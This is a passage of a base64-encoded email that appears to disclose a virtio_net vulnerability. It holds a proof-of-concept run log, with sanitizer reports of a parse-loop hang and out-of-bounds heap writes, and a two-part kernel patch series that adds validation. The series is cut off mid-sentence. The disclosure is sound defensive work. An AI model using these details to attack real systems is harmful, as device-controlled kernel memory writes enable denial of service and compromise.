ID0gNTY4IGJ5dGVzClsqXSByZXBseSBidWZmZXIgcmVzX3NpemUgKGRyaXZlciBrbWFsbG9jLCBk
ZXZpY2UgZmlsbHMpOiAzMjggYnl0ZXMKWypdIGRldmljZSByZXBseTogMzI4IGJ5dGVzIG9mIHZh
bGlkIHJlY29yZHMgKG1hdGNoZXMgcmVzX3NpemUpCltQQVNTXSBiZW5pZ24gcmVwbHkgcGFyc2Vk
LCB2YWx1ZXMgcm91bmQtdHJpcCAocnhfcGFja2V0cyBxMCA9IDEwMCksIGFsbCB3cml0ZXMgaW4g
Ym91bmRzCgotLS0tLS0tLS0tLS0tLS0tLSBDQVNFIDE6IHJlcGx5IHJlY29yZCB3aXRoIHNpemUg
PT0gMCAtPiBwYXJzZSBsb29wIG5ldmVyIHRlcm1pbmF0ZXMgLS0tLS0tLS0tLS0tLS0tLS0KWypd
IGRyaXZlciBjb25maWc6IGN1cnJfcXVldWVfcGFpcnM9MiBtYXhfcXVldWVfcGFpcnM9MiBjYXA9
MHg3ZgpbKl0gZGVzY19udW06IG51bV9yeD0xMiBudW1fdHg9MTEgbnVtX2NxPTIKWypdIHZpY3Rp
bSBvdXRwdXQgYnVmZmVyIChldGh0b29sKTogNzEgdTY0ID0gNTY4IGJ5dGVzClsqXSByZXBseSBi
dWZmZXIgcmVzX3NpemUgKGRyaXZlciBrbWFsbG9jLCBkZXZpY2UgZmlsbHMpOiAzMjggYnl0ZXMK
WypdIGRldmljZSByZXBseTogT05FIHJlY29yZCwgc2l6ZSA9PSAwLCB2cV9pbmRleD0wLCB0eXBl
PVJYX0JBU0lDClsqXSBkcml2ZXIgcGFyc2UgbG9vcCB2aXJ0aW9fbmV0LmM6NTAxNzogZm9yIChw
ID0gcmVwbHk7IHAgLSByZXBseSA8IHJlc19zaXplOyBwICs9IGhkci0+c2l6ZSkKWyFdIFNUSUxM
IElOU0lERSBUSEUgUEFSU0UgTE9PUCBhZnRlciAyczogNDU5MTMzODUgaXRlcmF0aW9ucywgcCBu
ZXZlciBhZHZhbmNlZCAocmVjb3JkIHNpemUgPT0gMCkKUkVTVUxUOiBpbmZpbml0ZSBsb29wIHJl
cHJvZHVjZWQgKGV4aXQgNDIgPSBraWxsZWQgd2hpbGUgc3Bpbm5pbmcpCgotLS0tLS0tLS0tLS0t
LS0tLSBDQVNFIDI6IHJlcGx5IHJlY29yZCB3aXRoIHZxX2luZGV4IG91dCBvZiByYW5nZSAtPiBP
T0IgV1JJVEUganVzdCBwYXN0IHRoZSBidWZmZXIgLS0tLS0tLS0tLS0tLS0tLS0KWypdIGRyaXZl
ciBjb25maWc6IGN1cnJfcXVldWVfcGFpcnM9MiBtYXhfcXVldWVfcGFpcnM9MiBjYXA9MHg3Zgpb
Kl0gZGVzY19udW06IG51bV9yeD0xMiBudW1fdHg9MTEgbnVtX2NxPTIKWypdIHZpY3RpbSBvdXRw
dXQgYnVmZmVyIChldGh0b29sKTogNzEgdTY0ID0gNTY4IGJ5dGVzClsqXSByZXBseSBidWZmZXIg
cmVzX3NpemUgKGRyaXZlciBrbWFsbG9jLCBkZXZpY2UgZmlsbHMpOiAzMjggYnl0ZXMKWypdIGF0
dGFja2VyIHJlY29yZDogdnFfaW5kZXg9MHgwMDA1IChvZGQgLT4gVFgpLCB0eXBlPVRYX0JBU0lD
ClsqXSBmaWxsX3N0YXRzIG9mZnNldCA9IDc1ICh1NjQgaW5kZXgpID0gYnl0ZSA2MDAKWypdIGJ1
ZmZlciBpcyA1NjggYnl0ZXMgLT4gZmlyc3Qgd3JpdGUgaXMgKzMyIGJ5dGVzIHBhc3QgdGhlIGVu
ZCwgdmFsdWUgPSAweDQxNDE0MTQxNDE0MTQxNDEKWypdIGhhbmRpbmcgYXR0YWNrZXIgcmVwbHkg
dG8gdGhlIHVudmFsaWRhdGVkIHBhcnNlIGxvb3AuLi4KLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0t
LS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0t
LQo9PTIwNzc9PUVSUk9SOiBBZGRyZXNzU2FuaXRpemVyOiBoZWFwLWJ1ZmZlci1vdmVyZmxvdyBv
biBhZGRyZXNzIDB4NTE2MDAwMDAwMmQ4IGF0IHBjIDB4NTYzNmZiZmViMzE0IGJwIDB4N2ZmZTk2
ZTI2NDUwIHNwIDB4N2ZmZTk2ZTI2NDQ4CldSSVRFIG9mIHNpemUgOCBhdCAweDUxNjAwMDAwMDJk
OCB0aHJlYWQgVDAKICAgICMwIDB4NTYzNmZiZmViMzEzIGluIHZpcnRuZXRfZmlsbF9zdGF0cyAv
aG9tZS9xdXluaGFuaC8vdmlydGlvLW5ldC1zdGF0cy1vb2IvcG9jLXZpcnRpby1uZXQtc3RhdHMu
YzoyNzkKICAgICMxIDB4NTYzNmZiZmViNDFlIGluIF9fdmlydG5ldF9nZXRfaHdfc3RhdHMgL2hv
bWUvcXV5bmhhbmgvdmlydGlvLW5ldC1zdGF0cy1vb2IvcG9jLXZpcnRpby1uZXQtc3RhdHMuYzoy
OTgKICAgICMyIDB4NTYzNmZiZmVkNDA2IGluIG1haW4gL2hvbWUvcXV5bmhhbmgvdmlydGlvLW5l
dC1zdGF0cy1vb2IvcG9jLXZpcnRpby1uZXQtc3RhdHMuYzo1NDEKICAgICMzIDB4N2Y2ZTMwMzIw
Y2E3ICAoL2xpYi94ODZfNjQtbGludXgtZ251L2xpYmMuc28uNisweDI5Y2E3KSAoQnVpbGRJZDog
OTNmNzBkMWE4YWUzNGY4ZTYzYzIyM2YxNTAwMzI3ZmJkNzE3Zjg3MSkKICAgICM0IDB4N2Y2ZTMw
MzIwZDY0IGluIF9fbGliY19zdGFydF9tYWluICgvbGliL3g4Nl82NC1saW51eC1nbnUvbGliYy5z
by42KzB4MjlkNjQpIChCdWlsZElkOiA5M2Y3MGQxYThhZTM0ZjhlNjNjMjIzZjE1MDAzMjdmYmQ3
MTdmODcxKQogICAgIzUgMHg1NjM2ZmJmZWEyNjAgaW4gX3N0YXJ0ICgvaG9tZS9xdXluaGFuaC92
aXJ0aW8tbmV0LXN0YXRzLW9vYi9wb2MrMHgzMjYwKSAoQnVpbGRJZDogNjlhMmZkMjM2MzU1YTA4
MmYyMzNkZmQ4YjA5NjM4ZWNmNjMzNjc3MikKCjB4NTE2MDAwMDAwMmQ4IGlzIGxvY2F0ZWQgMzIg
Ynl0ZXMgYWZ0ZXIgNTY4LWJ5dGUgcmVnaW9uIFsweDUxNjAwMDAwMDA4MCwweDUxNjAwMDAwMDJi
OCkKYWxsb2NhdGVkIGJ5IHRocmVhZCBUMCBoZXJlOgogICAgIzAgMHg3ZjZlMzA1ZGY2MTAgaW4g
Y2FsbG9jIC4uLy4uLy4uLy4uL3NyYy9saWJzYW5pdGl6ZXIvYXNhbi9hc2FuX21hbGxvY19saW51
eC5jcHA6NzcKICAgICMxIDB4NTYzNmZiZmVjMzcxIGluIG1haW4gL2hvbWUvcXV5bmhhbmgvdmly
dGlvLW5ldC1zdGF0cy1vb2IvcG9jLXZpcnRpby1uZXQtc3RhdHMuYzo0MjUKICAgICMyIDB4N2Y2
ZTMwMzIwY2E3ICAoL2xpYi94ODZfNjQtbGludXgtZ251L2xpYmMuc28uNisweDI5Y2E3KSAoQnVp
bGRJZDogOTNmNzBkMWE4YWUzNGY4ZTYzYzIyM2YxNTAwMzI3ZmJkNzE3Zjg3MSkKClNVTU1BUlk6
IEFkZHJlc3NTYW5pdGl6ZXI6IGhlYXAtYnVmZmVyLW92ZXJmbG93IC9ob21lL3F1eW5oYW5oL3Zp
cnRpby1uZXQtc3RhdHMtb29iL3BvYy12aXJ0aW8tbmV0LXN0YXRzLmM6Mjc5IGluIHZpcnRuZXRf
ZmlsbF9zdGF0cwpTaGFkb3cgYnl0ZXMgYXJvdW5kIHRoZSBidWdneSBhZGRyZXNzOgogIDB4NTE2
MDAwMDAwMDAwOiBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBm
YQogIDB4NTE2MDAwMDAwMDgwOiAwMCAwMCAwMCAwMCAwMCAwMCAwMCAwMCAwMCAwMCAwMCAwMCAw
MCAwMCAwMCAwMAogIDB4NTE2MDAwMDAwMTAwOiAwMCAwMCAwMCAwMCAwMCAwMCAwMCAwMCAwMCAw
MCAwMCAwMCAwMCAwMCAwMCAwMAogIDB4NTE2MDAwMDAwMTgwOiAwMCAwMCAwMCAwMCAwMCAwMCAw
MCAwMCAwMCAwMCAwMCAwMCAwMCAwMCAwMCAwMAogIDB4NTE2MDAwMDAwMjAwOiAwMCAwMCAwMCAw
MCAwMCAwMCAwMCAwMCAwMCAwMCAwMCAwMCAwMCAwMCAwMCAwMAo9PjB4NTE2MDAwMDAwMjgwOiAw
MCAwMCAwMCAwMCAwMCAwMCAwMCBmYSBmYSBmYSBmYVtmYV1mYSBmYSBmYSBmYQogIDB4NTE2MDAw
MDAwMzAwOiBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYQog
IDB4NTE2MDAwMDAwMzgwOiBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBm
YSBmYSBmYQogIDB4NTE2MDAwMDAwNDAwOiBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBm
YSBmYSBmYSBmYSBmYSBmYQogIDB4NTE2MDAwMDAwNDgwOiBmYSBmYSBmYSBmYSBmYSBmYSBmYSBm
YSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYQogIDB4NTE2MDAwMDAwNTAwOiBmYSBmYSBmYSBmYSBm
YSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYSBmYQpTaGFkb3cgYnl0ZSBsZWdlbmQgKG9u
ZSBzaGFkb3cgYnl0ZSByZXByZXNlbnRzIDggYXBwbGljYXRpb24gYnl0ZXMpOgogIEFkZHJlc3Nh
YmxlOiAgICAgICAgICAgMDAKICBQYXJ0aWFsbHkgYWRkcmVzc2FibGU6IDAxIDAyIDAzIDA0IDA1
IDA2IDA3IAogIEhlYXAgbGVmdCByZWR6b25lOiAgICAgICBmYQogIEZyZWVkIGhlYXAgcmVnaW9u
OiAgICAgICBmZAogIFN0YWNrIGxlZnQgcmVkem9uZTogICAgICBmMQogIFN0YWNrIG1pZCByZWR6
b25lOiAgICAgICBmMgogIFN0YWNrIHJpZ2h0IHJlZHpvbmU6ICAgICBmMwogIFN0YWNrIGFmdGVy
IHJldHVybjogICAgICBmNQogIFN0YWNrIHVzZSBhZnRlciBzY29wZTogICBmOAogIEdsb2JhbCBy
ZWR6b25lOiAgICAgICAgICBmOQogIEdsb2JhbCBpbml0IG9yZGVyOiAgICAgICBmNgogIFBvaXNv
bmVkIGJ5IHVzZXI6ICAgICAgICBmNwogIENvbnRhaW5lciBvdmVyZmxvdzogICAgICBmYwogIEFy
cmF5IGNvb2tpZTogICAgICAgICAgICBhYwogIEludHJhIG9iamVjdCByZWR6b25lOiAgICBiYgog
IEFTYW4gaW50ZXJuYWw6ICAgICAgICAgICBmZQogIExlZnQgYWxsb2NhIHJlZHpvbmU6ICAgICBj
YQogIFJpZ2h0IGFsbG9jYSByZWR6b25lOiAgICBjYgo9PTIwNzc9PUFCT1JUSU5HCgotLS0tLS0t
LS0tLS0tLS0tLSBDQVNFIDM6IHZxX2luZGV4ID0gMHhmZmZlIC0+IE9PQiBXUklURSB+MyBNQiBw
YXN0IHRoZSBidWZmZXIgKG1heCByZWFjaCkgLS0tLS0tLS0tLS0tLS0tLS0KWypdIGRyaXZlciBj
b25maWc6IGN1cnJfcXVldWVfcGFpcnM9MiBtYXhfcXVldWVfcGFpcnM9MiBjYXA9MHg3ZgpbKl0g
ZGVzY19udW06IG51bV9yeD0xMiBudW1fdHg9MTEgbnVtX2NxPTIKWypdIHZpY3RpbSBvdXRwdXQg
YnVmZmVyIChldGh0b29sKTogNzEgdTY0ID0gNTY4IGJ5dGVzClsqXSByZXBseSBidWZmZXIgcmVz
X3NpemUgKGRyaXZlciBrbWFsbG9jLCBkZXZpY2UgZmlsbHMpOiAzMjggYnl0ZXMKWypdIGF0dGFj
a2VyIHJlY29yZDogdnFfaW5kZXg9MHhmZmZlIChldmVuIC0+IFJYKSwgdHlwZT1SWF9CQVNJQwpb
Kl0gZmlsbF9zdGF0cyBvZmZzZXQgPSAzOTMyMzUgKHU2NCBpbmRleCkgPSBieXRlIDMxNDU4ODAK
WypdIGJ1ZmZlciBpcyA1NjggYnl0ZXMgLT4gZmlyc3Qgd3JpdGUgaXMgKzMxNDUzMTIgYnl0ZXMg
cGFzdCB0aGUgZW5kLCB2YWx1ZSA9IDB4NDE0MTQxNDE0MTQxNDE0MQpbKl0gaGFuZGluZyBhdHRh
Y2tlciByZXBseSB0byB0aGUgdW52YWxpZGF0ZWQgcGFyc2UgbG9vcC4uLgpBZGRyZXNzU2FuaXRp
emVyOkRFQURMWVNJR05BTAotLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0t
LS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0t
LS0tLS0KPT0yMDgxPT1FUlJPUjogQWRkcmVzc1Nhbml0aXplcjogU0VHViBvbiB1bmtub3duIGFk
ZHJlc3MgMHg1MTYwMDAzMDAxMTggKHBjIDB4NTVlOTQzNTFjMzE0IGJwIDB4N2ZmZDM1MzMxNGUw
IHNwIDB4N2ZmZDM1MzMxNDYwIFQwKQo9PTIwODE9PVRoZSBzaWduYWwgaXMgY2F1c2VkIGJ5IGEg
V1JJVEUgbWVtb3J5IGFjY2Vzcy4KICAgICMwIDB4NTVlOTQzNTFjMzE0IGluIHZpcnRuZXRfZmls
bF9zdGF0cyAvaG9tZS9xdXluaGFuaC92aXJ0aW8tbmV0LXN0YXRzLW9vYi9wb2MtdmlydGlvLW5l
dC1zdGF0cy5jOjI3OQogICAgIzEgMHg1NWU5NDM1MWM0MWUgaW4gX192aXJ0bmV0X2dldF9od19z
dGF0cyAvaG9tZS9xdXluaGFuaC92aXJ0aW8tbmV0LXN0YXRzLW9vYi9wb2MtdmlydGlvLW5ldC1z
dGF0cy5jOjI5OAogICAgIzIgMHg1NWU5NDM1MWU0MDYgaW4gbWFpbiAvaG9tZS9xdXluaGFuaC92
aXJ0aW8tbmV0LXN0YXRzLW9vYi9wb2MtdmlydGlvLW5ldC1zdGF0cy5jOjU0MQogICAgIzMgMHg3
ZmVmZTA3NjNjYTcgICgvbGliL3g4Nl82NC1saW51eC1nbnUvbGliYy5zby42KzB4MjljYTcpIChC
dWlsZElkOiA5M2Y3MGQxYThhZTM0ZjhlNjNjMjIzZjE1MDAzMjdmYmQ3MTdmODcxKQogICAgIzQg
MHg3ZmVmZTA3NjNkNjQgaW4gX19saWJjX3N0YXJ0X21haW4gKC9saWIveDg2XzY0LWxpbnV4LWdu
dS9saWJjLnNvLjYrMHgyOWQ2NCkgKEJ1aWxkSWQ6IDkzZjcwZDFhOGFlMzRmOGU2M2MyMjNmMTUw
MDMyN2ZiZDcxN2Y4NzEpCiAgICAjNSAweDU1ZTk0MzUxYjI2MCBpbiBfc3RhcnQgKC9ob21lL3F1
eW5oYW5oL3ZpcnRpby1uZXQtc3RhdHMtb29iL3BvYysweDMyNjApIChCdWlsZElkOiA2OWEyZmQy
MzYzNTVhMDgyZjIzM2RmZDhiMDk2MzhlY2Y2MzM2NzcyKQoKQWRkcmVzc1Nhbml0aXplciBjYW4g
bm90IHByb3ZpZGUgYWRkaXRpb25hbCBpbmZvLgpTVU1NQVJZOiBBZGRyZXNzU2FuaXRpemVyOiBT
RUdWIC9ob21lL3F1eW5oYW5oL3ZpcnRpby1uZXQtc3RhdHMtb29iL3BvYy12aXJ0aW8tbmV0LXN0
YXRzLmM6Mjc5IGluIHZpcnRuZXRfZmlsbF9zdGF0cwo9PTIwODE9PUFCT1JUSU5HCgotLS0tLS0t
LS0tLS0tLS0tLSBDQVNFIDQ6IHRoZSBzYW1lIHRocmVlIHJlcGxpZXMgYWdhaW5zdCB0aGUgcGF0
Y2hlZCBwYXJzZSBsb29wIC0tLS0tLS0tLS0tLS0tLS0tClsqXSBkcml2ZXIgY29uZmlnOiBjdXJy
X3F1ZXVlX3BhaXJzPTIgbWF4X3F1ZXVlX3BhaXJzPTIgY2FwPTB4N2YKWypdIGRlc2NfbnVtOiBu
dW1fcng9MTIgbnVtX3R4PTExIG51bV9jcT0yClsqXSB2aWN0aW0gb3V0cHV0IGJ1ZmZlciAoZXRo
dG9vbCk6IDcxIHU2NCA9IDU2OCBieXRlcwpbKl0gcmVwbHkgYnVmZmVyIHJlc19zaXplIChkcml2
ZXIga21hbGxvYywgZGV2aWNlIGZpbGxzKTogMzI4IGJ5dGVzClsqXSBwYXRjaGVkIHBhcnNlIGxv
b3AgCltQQVNTXSBwYXRjaGVkIHBhcnNlcjogYmVuaWduIHJlcGx5IHN0aWxsIHBhcnNlZCAocnhf
cGFja2V0cyBxMCA9IDEwMCkKW1BBU1NdIHBhdGNoZWQgcGFyc2VyOiBzaXplPT0wIHJlY29yZCBy
ZWplY3RlZCwgbG9vcCB0ZXJtaW5hdGVkIChubyBzcGluKQpbUEFTU10gcGF0Y2hlZCBwYXJzZXI6
IHZxX2luZGV4PTUgcmVjb3JkIHJlamVjdGVkLCBhbGwgNzEgb3V0cHV0IGVudHJpZXMgdW50b3Vj
aGVkCgotLS0tLS0tLS0tLS0tLS0tLURPTkUgLS0tLS0tLS0tLS0tLS0tLS0KQWRkcmVzc1Nhbml0
aXplciBlcnJvcnMgaW4gbG9nOiAyCg==
--000000000000b68c980663483555
Content-Type: application/octet-stream; 
	name="virtio-net-device-stats-oob-write.patch"
Content-Disposition: attachment; 
	filename="virtio-net-device-stats-oob-write.patch"
Content-Transfer-Encoding: base64
Content-ID: <f_mxztpbd62>
X-Attachment-Id: f_mxztpbd62

RnJvbSBiZTJlZjRlMDY0YWE3NDJjNTk4ZGY3OGRlYjY5YWQ4NWNjNDQzODdmIE1vbiBTZXAgMTcg
MDA6MDA6MDAgMjAwMQpGcm9tOiBRdXluaCBBbmggcXV5bmhhbmhoaDc1QGdtYWlsLmNvbQpEYXRl
OiBXZWQsIDIzIERlYyAyMDI2IDA3OjIyOjAwICswMDAwClN1YmplY3Q6IFtQQVRDSCAxLzJdIHZp
cnRpb19uZXQ6IHZhbGlkYXRlIGRldmljZS1zdGF0cyByZXBseSByZWNvcmQgc3RyaWRlCgpUaGUg
ZGV2aWNlLXN0YXRzIHJlcGx5IHJlY29yZHMgY29tZSBzdHJhaWdodCBmcm9tIHRoZSB2aXJ0aW8g
YmFja2VuZAooUUVNVSwgYSB2aG9zdC11c2VyIGFwcGxpY2F0aW9uLCBhIFZEVVNFIGRhZW1vbiwg
Li4uKTogYSBtYWxpY2lvdXMgb3IKY29tcHJvbWlzZWQgZGV2aWNlIGNvbnRyb2xzIGV2ZXJ5IGJ5
dGUgb2YgdGhlIHJlcGx5IGJ1ZmZlciwgYW5kIHRoZQpkcml2ZXIgcGFyc2VzIGl0IHdpdGhvdXQg
YW55IHZhbGlkYXRpb246CgoJZm9yIChwID0gcmVwbHk7IHAgLSByZXBseSA8IHJlc19zaXplOyBw
ICs9IGxlMTZfdG9fY3B1KGhkci0+c2l6ZSkpIHsKCQloZHIgPSBwOwoJCXFpZCA9IGxlMTZfdG9f
Y3B1KGhkci0+dnFfaW5kZXgpOwoJCXZpcnRuZXRfZmlsbF9zdGF0cyh2aSwgcWlkLCBjdHgsIHAs
IGZhbHNlLCBoZHItPnR5cGUpOwoJfQoKaGRyLT5zaXplIGlzIHVzZWQgYXMgdGhlIGxvb3Agc3Ry
aWRlLiBBIGJhY2tlbmQgcmV0dXJuaW5nIGEgcmVjb3JkIHdpdGgKc2l6ZSA9PSAwIG1ha2VzIHAg
bmV2ZXIgYWR2YW5jZSwgc28gYW4gdW5wcml2aWxlZ2VkIHVzZXIgcnVubmluZwpgZXRodG9vbCAt
U2AgKG9yIHJlYWRpbmcgcXVldWUgc3RhdHMpIHNwaW5zIHRoZSBDUFUgaW5zaWRlIHRoaXMgbG9v
cApmb3JldmVyIChzb2Z0IGxvY2t1cDsgbm8gbG9jayBpcyBoZWxkLCB0aGUgZGFtYWdlIGlzIG9u
ZSBidXJuZWQgQ1BVIHBlcgpjYWxsKS4gQSBzdHJpZGUgc21hbGxlciB0aGFuIHRoZSByZWNvcmQg
aGVhZGVyIGRlc3luY2hyb25pemVzIHRoZQpwYXJzZTogbGF0ZXIgaXRlcmF0aW9ucyB0aGVuIG1p
c2ludGVycHJldCBhcmJpdHJhcnkgcmVwbHkgYnl0ZXMgYXMgYQpyZWNvcmQgaGVhZGVyLCBhbmQg
dGhlIGhlYWRlciBmaWVsZHMgdGhlbXNlbHZlcyBjYW4gYmUgcmVhZCBwYXN0IHRoZQplbmQgb2Yg
dGhlIHJlcGx5IGJ1ZmZlciAocCBtYXkgc2l0IGFueXdoZXJlIGluCltyZXBseSwgcmVwbHkgKyBy
ZXNfc2l6ZSkpLgoKVmFsaWRhdGUgZXZlcnkgcmVjb3JkIGJlZm9yZSBpdCBpcyB1c2VkOiB0aGUg
aGVhZGVyIG11c3QgZml0IGluc2lkZSB0aGUKcmVwbHkgYnVmZmVyLCB0aGUgc3RyaWRlIG11c3Qg
Y292ZXIgYXQgbGVhc3QgdGhlIGhlYWRlciwgYW5kIHRoZSByZWNvcmQKbXVzdCBlbmQgaW5zaWRl
IHRoZSByZXBseSBidWZmZXIuIEFueSB2aW9sYXRpb24gZW5kcyB0aGUgcGFyc2UgLSB0aGUKc3Rh
dGlzdGljcyBhcmUgc2ltcGx5IGluY29tcGxldGUsIHdoaWNoIGlzIGhvdyBhIHNob3J0IHJlcGx5
IGlzIGFscmVhZHkKdHJlYXRlZCBlbHNld2hlcmUuCgpUaGlzIHBhdGNoIGZpeGVzIHRoZSBEb1Mg
YW5kIHRoZSBvdXQtb2YtYm91bmRzIHJlYWQuIFRoZSBvdXQtb2YtYm91bmRzCldSSVRFIHJlYWNo
ZWQgdGhyb3VnaCBhbiB1bnZhbGlkYXRlZCB2cV9pbmRleCBpcyBmaXhlZCBieSB0aGUgbmV4dApw
YXRjaC4KClNpZ25lZC1vZmYtYnk6IFF1eW5oIEFuaCBxdXluaGFuaGhoNzVAZ21haWwuY29tCi0t
LQogZHJpdmVycy9uZXQvdmlydGlvX25ldC5jIHwgMjAgKysrKysrKysrKysrKysrKysrKysKIDEg
ZmlsZSBjaGFuZ2VkLCAyMCBpbnNlcnRpb25zKCspCgpkaWZmIC0tZ2l0IGEvZHJpdmVycy9uZXQv
dmlydGlvX25ldC5jIGIvZHJpdmVycy9uZXQvdmlydGlvX25ldC5jCmluZGV4IDFjZDY0ZjkuLjMy
MmQ3ZmEgMTAwNjQ0Ci0tLSBhL2RyaXZlcnMvbmV0L3ZpcnRpb19uZXQuYworKysgYi9kcml2ZXJz
L25ldC92aXJ0aW9fbmV0LmMKQEAgLTUwMTUsNyArNTAxNSwyNyBAQCBzdGF0aWMgaW50IF9fdmly
dG5ldF9nZXRfaHdfc3RhdHMoc3RydWN0IHZpcnRuZXRfaW5mbyAqdmksCiAJCXJldHVybiBvazsK
IAogCWZvciAocCA9IHJlcGx5OyBwIC0gcmVwbHkgPCByZXNfc2l6ZTsgcCArPSBsZTE2X3RvX2Nw
dShoZHItPnNpemUpKSB7CisJCXVuc2lnbmVkIGludCBzaXplOworCiAJCWhkciA9IHA7CisKKwkJ
LyogVGhlIHJlcGx5IHJlY29yZHMgY29tZSBzdHJhaWdodCBmcm9tIHRoZSAodW50cnVzdGVkKQor
CQkgKiBkZXZpY2UuIEEgcmVjb3JkIG11c3QgY29udGFpbiBhdCBsZWFzdCB0aGUgaGVhZGVyIGFu
ZAorCQkgKiBtdXN0IGVuZCBpbnNpZGUgdGhlIHJlcGx5IGJ1ZmZlcjogaGRyLT5zaXplIGlzIHRo
ZSBsb29wCisJCSAqIHN0cmlkZSwgc28gYSBzdHJpZGUgb2YgemVybyAob3IgYSB0cnVuY2F0ZWQg
aGVhZGVyKQorCQkgKiBuZXZlciBhZHZhbmNlcyBwIGFuZCBzcGlucyB0aGUgbG9vcCBmb3JldmVy
LCBhbmQgYQorCQkgKiBkZXN5bmNocm9uaXplZCBzdHJpZGUgbWFrZXMgbGF0ZXIgaXRlcmF0aW9u
cyByZWFkIGEKKwkJICogcmVjb3JkIGhlYWRlciBmcm9tIGFyYml0cmFyeSByZXBseSBieXRlcywg
cG9zc2libHkgcGFzdAorCQkgKiB0aGUgZW5kIG9mIHRoZSBidWZmZXIuCisJCSAqLworCQlpZiAo
KHNpemVfdCkocmVzX3NpemUgLSAocCAtIHJlcGx5KSkgPCBzaXplb2YoKmhkcikpCisJCQlicmVh
azsKKworCQlzaXplID0gbGUxNl90b19jcHUoaGRyLT5zaXplKTsKKwkJaWYgKHNpemUgPCBzaXpl
b2YoKmhkcikgfHwKKwkJICAgIChzaXplX3QpKHAgLSByZXBseSkgKyBzaXplID4gKHNpemVfdCly
ZXNfc2l6ZSkKKwkJCWJyZWFrOworCiAJCXFpZCA9IGxlMTZfdG9fY3B1KGhkci0+dnFfaW5kZXgp
OwogCQl2aXJ0bmV0X2ZpbGxfc3RhdHModmksIHFpZCwgY3R4LCBwLCBmYWxzZSwgaGRyLT50eXBl
KTsKIAl9Ci0tIAoyLjQ3LjMKCgpGcm9tIGQzYmQ1ZTRlNjgwOWQ2NGUyOGE1ZDU5ZmRiZTRhZWRm
N2U3ZDhkODEgTW9uIFNlcCAxNyAwMDowMDowMCAyMDAxCkZyb206IFF1eW5oIEFuaCBxdXluaGFu
aGhoNzVAZ21haWwuY29tCkRhdGU6IFdlZCwgMjMgRGVjIDIwMjYgMDc6MjI6MDAgKzAwMDAKU3Vi
amVjdDogW1BBVENIIDIvMl0gdmlydGlvX25ldDogd2hpdGVsaXN0IHRoZSB2cSBpbmRleCBpbiBk
ZXZpY2Utc3RhdHMgcmVwbHkKIHJlY29yZHMKCmhkci0+dnFfaW5kZXggb2YgYSBkZXZpY2Utc3Rh
dHMgcmVwbHkgcmVjb3JkIGlzIG5vdCBjaGVja2VkIGFnYWluc3QgdGhlCnNldCBvZiB2cXMgdGhl
IGRyaXZlciBhc2tlZCBzdGF0aXN0aWNzIGZvci4gdnFfdHlwZSgpIG1hcHMgZXZlcnkgZXZlbgpx
aWQgdG8gYW4gUlggcXVldWUgYW5kIGV2ZXJ5IG9kZCBxaWQgdG8gYSBUWCBxdWV1ZSwgd2l0aG91
dCBhbnkgYm91bmQgYnkKY3Vycl9xdWV1ZV9wYWlycywgYW5kIHZpcnRuZXRfZmlsbF9zdGF0cygp
IHRoZW4gdXNlcyBxaWQgLyAyIGFzIHRoZQpxdWV1ZSBzbG90IGluIHRoZSBvdXRwdXQgYnVmZmVy
OgoKCW9mZnNldCArPSBudW1fY3EgKyBudW1fcnggKiB2aS0+Y3Vycl9xdWV1ZV9wYWlycyArCgkJ
ICBudW1fdHggKiAocWlkIC8gMik7CgkuLi4KCWN0eC0+ZGF0YVtvZmZzZXQgKyBpXSA9IGxlNjRf
dG9fY3B1KCp2KTsKClRoZSBvdXRwdXQgYnVmZmVyIGlzIHNpemVkIGZyb20gdGhlIHJlcXVlc3Rl
ZCBzdGF0aXN0aWNzCihnZXRfc3NldF9jb3VudCgpKSwgc28gYSBiYWNrZW5kIHJldHVybmluZyBh
IHJlY29yZCB3aXRoIGEgbGFyZ2UKdnFfaW5kZXggbWFrZXMgdGhlIGRyaXZlciB3cml0ZSB0aGUg
NjQtYml0IHZhbHVlcyByZWFkIGJhY2sgZnJvbSB0aGUKcmVwbHkgZmFyIHBhc3QgdGhlIGVuZCBv
ZiB0aGUgZXRodG9vbCBzdGF0cyBidWZmZXIuIFdpdGggYWxsIGRldmljZQpzdGF0IGNsYXNzZXMg
bmVnb3RpYXRlZCBhbmQgY3Vycl9xdWV1ZV9wYWlycyA9IDIsIHRoZSBmaXJzdCB3cml0ZSBsYW5k
cwp1cCB0byB+My4wIE1CIGJleW9uZCBhIDU2OC1ieXRlIGFsbG9jYXRpb247IGJvdGggdGhlIG9m
ZnNldCAodnFfaW5kZXgKdXAgdG8gMHhmZmZmKSBhbmQgdGhlIHZhbHVlIGFyZSBmdWxseSBkZXZp
Y2UtY29udHJvbGxlZC4gQW4KdW5wcml2aWxlZ2VkIGd1ZXN0IHVzZXIgdHJpZ2dlcnMgaXQgd2l0
aCBgZXRodG9vbCAtU2AuCgpPbmx5IGFjY2VwdCByZWNvcmRzIGZvciB2cXMgdGhlIGRyaXZlciBh
Y3R1YWxseSByZXF1ZXN0ZWQ6IDAgLi4KMiAqIGN1cnJfcXVldWVfcGFpcnMgLSAxLCBwbHVzIHRo
ZSBjb250cm9sIHZxIChtYXhfcXVldWVfcGFpcnMgKiAyKQp3aGVuIGNvbnRyb2wtcXVldWUgc3Rh
dGlzdGljcyB3ZXJlIHJlcXVlc3RlZC4gUmVjb3JkcyBmb3IgYW55dGhpbmcgZWxzZQplbmQgdGhl
IHBhcnNlLCB0aGUgc2FtZSB3YXkgYSBtYWxmb3JtZWQgcmVjb3JkIGlzIGhhbmRsZWQgYnkgdGhl
CnByZXZpb3VzIHBhdGNoLgoKU2luY2UgdGhlIGludHJvZHVjdGlvbiBvZiBWSVJUSU9fTkVUX0Zf
